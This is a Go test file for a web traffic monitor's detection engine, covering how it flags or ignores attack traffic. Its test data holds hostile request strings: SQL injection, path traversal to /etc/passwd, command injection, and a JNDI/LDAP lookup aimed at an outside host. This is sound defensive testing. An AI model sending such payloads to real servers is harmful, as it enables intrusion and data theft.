package engine

import (
	"context"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"webtrafficmonitor/parse"
)

// The ways past version 1.5 that its security review found.
func TestReviewOfVersion15(t *testing.T) {
	long := strings.Repeat("a", 220)
	const passwd = "/d?f=../../../../etc/passwd"
	for _, c := range []struct {
		name   string
		set    func(*Settings)
		o      parse.Options
		attack func(traffic)
		want   string // severity and part of the title; none: must stay quiet
		most   int    // alerts
	}{
		{"one SQL injection that worked", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", union, 200, 900, "") }, "critical SQL injection from " + bad, 1},
		{"one file read that worked", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", passwd, 200, 900, "") }, "critical Path traversal from " + bad, 1},
		{"one of each that was refused", nil, parse.Options{}, func(g traffic) {
			g.add(100, 5, bad, "-", "GET", union, 403, 900, "")
			g.add(100, 6, bad, "-", "GET", passwd, 404, 900, "")
		}, "", 0},
		{"on the front page, which stayed the same", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", "/?id=1%27%20union%20select%201", 200, 7000, "") }, "", 0},
		{"one page for every address", nil, parse.Options{}, func(g traffic) {
			for i, p := range []string{"/.env", "/a.sql", "/x.bak"} {
				g.add(20, 5+i, "203.0.113.5", "-", "GET", p, 200, 7777, "")
			}
			for i, p := range []string{"/a", "/b", "/c"} { // these teach it that size
				g.add(30+i, 5, "203.0.113.5", "-", "GET", p+"?id=1%27%20union%20select%201", 200, 7777, "")
			}
			g.add(100, 5, bad, "-", "GET", union, 200, 7777, "")
		}, "critical SQL injection from 203.0.113.5", 2},
		{"operators of an ordinary filter", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", "/api/items?filters[price][$lt]=50", 200, 900, "") }, "", 0},
		{"fifty injections with equal answers", nil, parse.Options{}, func(g traffic) {
			for i := range 50 {
				g.add(100, i, bad, "-", "GET", union, 200, 5000, "")
			}
		}, "critical SQL injection from " + bad, 1},

		{"method in small letters", nil, parse.Options{}, func(g traffic) {
			g.add(100, 5, bad, "-", "get", "/index.php?p="+long+"&id=1;cat%20/etc/passwd", 200, 900, "")
		}, "critical Command or code injection", 1},
		{"method of its own", nil, parse.Options{}, func(g traffic) {
			g.add(100, 5, bad, "-", "ABCDEFGHIJKLMNOPQRSTUVWXYZ1", "/index.php?p="+long+"&id=1;cat%20/etc/passwd", 200, 900, "")
		}, "critical Command or code injection", 1},
		{"no method at all", nil, parse.Options{}, func(g traffic) {
			g.add(100, 5, bad, "-", "?? "+long, "&id=1;cat%20/etc/passwd", 200, 900, "")
		}, "critical Command or code injection", 1},

		{"slow, from a new address each time", nil, parse.Options{}, func(g traffic) {
			for m := range 170 {
				for j := range 9 {
					g.add(m+5, 30+j, fmt.Sprintf("%d.%d.3.3", 130+j, m), "-", "GET", union, 403, 900, "")
				}
			}
		}, "warning Attack spread", 1},
		{"one a minute, from one IPv6 connection", nil, parse.Options{}, func(g traffic) {
			for m := range 170 {
				g.add(m+5, 30, fmt.Sprintf("2001:db8:1:2::%x", m+1), "-", "GET", union, 403, 900, "")
			}
		}, "warning SQL injection", 6},
		{"what reaches every site", nil, parse.Options{}, func(g traffic) {
			for m := range 9 {
				g.add(m*19+5, 30, fmt.Sprintf("%d.7.3.3", 130+m), "-", "GET", "/cgi-bin/luci/;stok=/locale", 404, 300, "")
				g.add(m*19+9, 30, fmt.Sprintf("%d.8.3.3", 130+m), "-", "GET", "/.env", 404, 300, "")
			}
		}, "", 0},

		{"command after a crash", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", command, 500, 900, "") }, "warning Command or code injection", 1},
		{"command after a redirect", nil, parse.Options{}, func(g traffic) { g.add(100, 5, bad, "-", "GET", command, 302, 0, "") }, "warning Command or code injection", 1},
		{"site that redirects everything", nil, parse.Options{}, func(g traffic) {
			for i := range 12 {
				g.add(20+i*10, 5, fmt.Sprintf("203.0.113.%d", i+1), "-", "GET", fmt.Sprintf("/x%c?h=1;id", 'a'+i), 302, 0, "")
			}
		}, "warning Command or code injection", 2},

		{"file that comes back", nil, parse.Options{}, func(g traffic) {
			g.add(20, 5, bad, "-", "GET", "/.env", 200, 812, "")
			g.add(60, 5, bad, "-", "GET", "/.env", 404, 300, "")
			g.add(110, 5, "203.0.113.9", "-", "GET", "/.env", 200, 812, "")
		}, "critical Sensitive file", 2},
		{"file that stays", nil, parse.Options{}, func(g traffic) {
			for i := range 8 {
				g.add(20+i*18, 5, fmt.Sprintf("203.0.113.%d", i+1), "-", "GET", "/.env", 200, 812, "")
			}
		}, "critical Sensitive file", 1},

		{"attack as user name", nil, parse.Options{}, func(g traffic) {
			for i := range 5 {
				g.add(100, i, bad, "${jndi:ldap://198.51.100.9/a}", "GET", "/page/1", 200, 3000+i, "")
			}
		}, "critical Command or code injection", 1},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			_, al := scenario(t, c.set, c.o, c.attack)
			var got []string
			for _, a := range al {
				got = append(got, a.Severity+" "+a.Title)
			}
			if c.want != "" && !slices.ContainsFunc(got, func(s string) bool { return strings.HasPrefix(s, c.want) }) || len(got) > c.most {
				t.Errorf("want %q, got %q", c.want, got)
			}
			if c.name == "file that comes back" && len(got) != 2 {
				t.Errorf("reported %d times", len(got))
			}
		})
	}
}

// Decoys must not hide the client whose attack worked.
func TestDecoys(t *testing.T) {
	t.Parallel()
	decoys := func(g traffic) {
		for i := range 11 {
			for k := range 12 {
				g.add(98, k*4, fmt.Sprintf("198.51.%d.7", i+1), "-", "GET", fmt.Sprintf("/phpmyadmin%d/", k), 404, 300, "")
			}
		}
	}
	_, al := scenario(t, nil, parse.Options{}, func(g traffic) {
		decoys(g)
		g.add(99, 5, bad, "-", "GET", command, 200, 900, "")
	})
	if !slices.ContainsFunc(al, func(a Alert) bool { return a.Client == bad && a.Severity == "critical" }) {
		t.Errorf("hidden: %+v", al)
	}
	_, al = scenario(t, nil, parse.Options{}, func(g traffic) {
		decoys(g)
		for i := range 60 {
			g.add(99+i/30, i%30, fmt.Sprintf("%d.44.5.6", 60+i), "-", "GET", union, 200, 900+i, "")
		}
	})
	if len(al) > 13 {
		t.Errorf("%d alerts", len(al))
	}
	for _, a := range al {
		if a.Title == "Attack from many clients at once" && !strings.Contains(a.Detail, "SQL injection (some answered with success), sensitive file probe") {
			t.Error(a.Detail)
		}
	}
}

// Thousands of addresses that each succeed once are one incident.
func TestManyOnceEach(t *testing.T) {
	_, l := scenario(t, nil, parse.Options{}, func(g traffic) {
		for m := range 170 {
			for j := range 9 {
				g.add(m+5, 30+j, fmt.Sprintf("%d.%d.3.3", 130+j, m), "-", "GET", "/p?id=1%27%20union%20select%201", 200, 5000+m*9+j, "")
			}
		}
	})
	all := 0
	for _, a := range l {
		if a.Severity == "critical" {
			all++
		}
	}
	if all == 0 || len(l) > 15 {
		t.Errorf("%d alerts, %d critical", len(l), all)
	}
}

// A name in the log proves nothing unless the server asked for it.
func TestMadeUpNames(t *testing.T) {
	t0 := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	ps := &Posture{}
	see := func(ip, user, method, path string, status int, at time.Duration) string {
		r := rec(t0.Add(at), ip, method, path, "", status)
		r.User = user
		return ps.check(r, "", parse.IsLoginPath(path), func(string) string { return "" })
	}
	for i := range 100 {
		see(fmt.Sprintf("20.%d.1.1", i%50), "", "GET", "/admin", 401, time.Duration(i)*time.Minute)
	}
	see("30.1.1.1", "", "GET", "/admin", 401, 3*time.Hour)
	if s := see("30.1.1.1", "ann", "GET", "/admin", 200, 3*time.Hour+time.Second); s != "" {
		t.Errorf("an ordinary sign-in: %q", s)
	}
	if s := see("30.1.1.2", "ann", "GET", "/admin", 200, 5*time.Hour); s != "" {
		t.Errorf("a known name without asking: %q", s)
	}
	see("40.1.1.1", "x", "GET", "/", 200, 5*time.Hour) // a public page proves nothing
	if s := see("40.1.1.1", "x", "GET", "/admin", 200, 5*time.Hour); !strings.HasPrefix(s, "access|/admin|") || !strings.Contains(s, `"x"`) {
		t.Errorf("a made-up name got in unnoticed: %q", s)
	}
}

// Many sites also redirect after a wrong password, back to the form.
func TestFailedSignInRedirects(t *testing.T) {
	t0 := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	ps := &Posture{}
	see := func(ip, method, path string, status int, at time.Duration) string {
		return ps.check(rec(t0.Add(at), ip, method, path, "", status), "", parse.IsLoginPath(path), func(string) string { return "" })
	}
	for i := range 60 {
		ip, at := fmt.Sprintf("20.%d.1.1", i), time.Duration(i)*time.Minute
		see(ip, "GET", "/admin/users", 302, at)
		see(ip, "GET", "/login", 200, at+time.Second)
	}
	see("30.1.1.1", "POST", "/login", 302, 2*time.Hour)
	see("30.1.1.1", "GET", "/login", 200, 2*time.Hour+time.Second)
	if see("30.1.1.1", "GET", "/admin/users", 200, 2*time.Hour+2*time.Second) == "" {
		t.Error("a failed sign-in counted as one")
	}
	see("30.1.1.2", "POST", "/login", 302, 2*time.Hour)
	see("30.1.1.2", "GET", "/home", 302, 2*time.Hour+time.Second)
	see("30.1.1.2", "GET", "/style.css", 200, 2*time.Hour+2*time.Second)
	if s := see("30.1.1.2", "GET", "/admin/users", 200, 20*time.Hour); s != "" {
		t.Errorf("an administrator raised an alarm: %q", s)
	}
}

// What silences a rule for the whole site is refused or brought to mind.
func TestQuietWaysToSilence(t *testing.T) {
	t.Parallel()
	e, _ := scenario(t, nil, parse.Options{}, func(traffic) {})
	set := func(f func(*Settings)) error {
		s := e.Settings()
		s.Tuning = maps0(s.Tuning)
		f(&s)
		return e.SetSettings(s)
	}
	for x, ok := range map[string]bool{"/*": false, "/?* /*/* /*/*/*": false, "/?*": true, "/api/* /search": true} {
		err := set(func(s *Settings) { s.Tuning["sqli"] = Tuning{Except: strings.Fields(x)} })
		if (err == nil) != ok {
			t.Errorf("%s: %v", x, err)
		}
	}
	if err := set(func(s *Settings) {
		s.Tuning = map[string]Tuning{"sqli": {Except: []string{"/search/*"}}, "attacks": {Min: 1e6}, "log": {Off: true}, "habit": {Off: true}}
		s.AttackHits, s.SlowHits = 1e6, 1e6
	}); err != nil {
		t.Fatal(err)
	}
	if s := e.Settings(); s.Tuning["log"].Off || s.Tuning["habit"].Off {
		t.Error("a rule that guards the monitor was switched off")
	}
	l := e.Recommend("", true)
	i := slices.IndexFunc(l, func(a Advice) bool { return a.ID == "limits-high" })
	if i < 0 || !l[i].Pinned || !strings.Contains(l[i].Why, "Surge of attack requests") {
		t.Fatalf("no reminder: %+v", l)
	}
	if err := e.ApplyAdvice("limits-high", true); err != nil || e.Settings().AttackHits != 3 || e.Settings().SlowHits != 10 || e.Settings().Tuning["attacks"].Min != 0 {
		t.Errorf("%v %+v", err, e.Settings())
	}
}

// IIS did not log sizes by default. Then every answer is news.
func TestLogWithoutSizes(t *testing.T) {
	for _, sized := range []bool{false, true} {
		for _, c := range []struct {
			name   string
			uris   []string
			want   string
			alerts int
		}{
			{"secrets", []string{"/composer.json", "/package.json", "/info.php", "/.env", "/backup.sql"}, "Sensitive file may be public", 2},
			{"injection", []string{"/a?id=1'+union+select+1", "/b?id=1'+union+select+1", "/c?id=1'+union+select+1", "/ping?h=1;cat+/etc/passwd"}, "Command or code injection", 1},
		} {
			var b strings.Builder
			b.WriteString("#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status")
			if sized {
				b.WriteString(" sc-bytes")
			}
			b.WriteString("\n")
			row := func(min, sec int, ip, uri string, n int) {
				p, q, _ := strings.Cut(uri, "?")
				if q == "" {
					q = "-"
				}
				fmt.Fprintf(&b, "%s GET %s %s %s Mozilla/5.0+Chrome/120 200", time.Date(2026, 12, 20, 10, min, sec, 0, time.UTC).Format("2006-01-02 15:04:05"), p, q, ip)
				if sized {
					fmt.Fprint(&b, " ", n)
				}
				b.WriteString("\n")
			}
			for m := range 60 {
				for i := range 20 {
					row(m, i, fmt.Sprintf("20.%d.7.1", i), fmt.Sprintf("/page/%d", i), 3000+i)
				}
				if m >= 30 && m-30 < len(c.uris) {
					row(m, 40, "198.51.100.1", c.uris[m-30], 500+m)
				}
			}
			e := open(t, t.TempDir(), nil)
			src, _ := e.AddSource("T", nil, parse.Options{})
			if _, err := e.Import(context.Background(), src, []string{"a"}, func(string) (io.ReadCloser, error) { return io.NopCloser(strings.NewReader(b.String())), nil }); err != nil {
				t.Fatal(err)
			}
			n := 0
			for _, a := range alerts(e) {
				if a.Severity == "critical" && strings.HasPrefix(a.Title, c.want) {
					n++
				}
			}
			if n != c.alerts {
				t.Errorf("%s, sized %v: %d alerts: %+v", c.name, sized, n, alerts(e))
			}
			if slices.ContainsFunc(e.Recommend("", true), func(a Advice) bool { return a.ID == "log-size" }) == sized {
				t.Errorf("sized %v: advice", sized)
			}
			e.Close()
		}
	}
}

// Newer attacks can be added in a file.
func TestProductsFile(t *testing.T) {
	dir := t.TempDir()
	defer parse.UseProducts(strings.NewReader(""))
	p := filepath.Join(dir, ProductsName)
	os.WriteFile(p, []byte("# comment\nAcme portal | /acme/Setup.do | step=9\n"), 0o600)
	e := open(t, dir, nil)
	defer e.Close()
	hit := func(q string) bool {
		return rec(time.Now(), "1.2.3.4", "GET", "/acme/setup.do", q, 200).Threat&parse.RCE != 0
	}
	if !hit("step=9") || hit("step=1") {
		t.Error("the file is not in use")
	}
	os.WriteFile(p, []byte("Everything | /\n"), 0o600)
	e.reloadProducts()
	if hit("step=1") || !hit("step=9") {
		t.Error("a line that matches everything was accepted")
	}
	os.Remove(p)
	e.reloadProducts()
	if hit("step=9") {
		t.Error("still in use")
	}
}
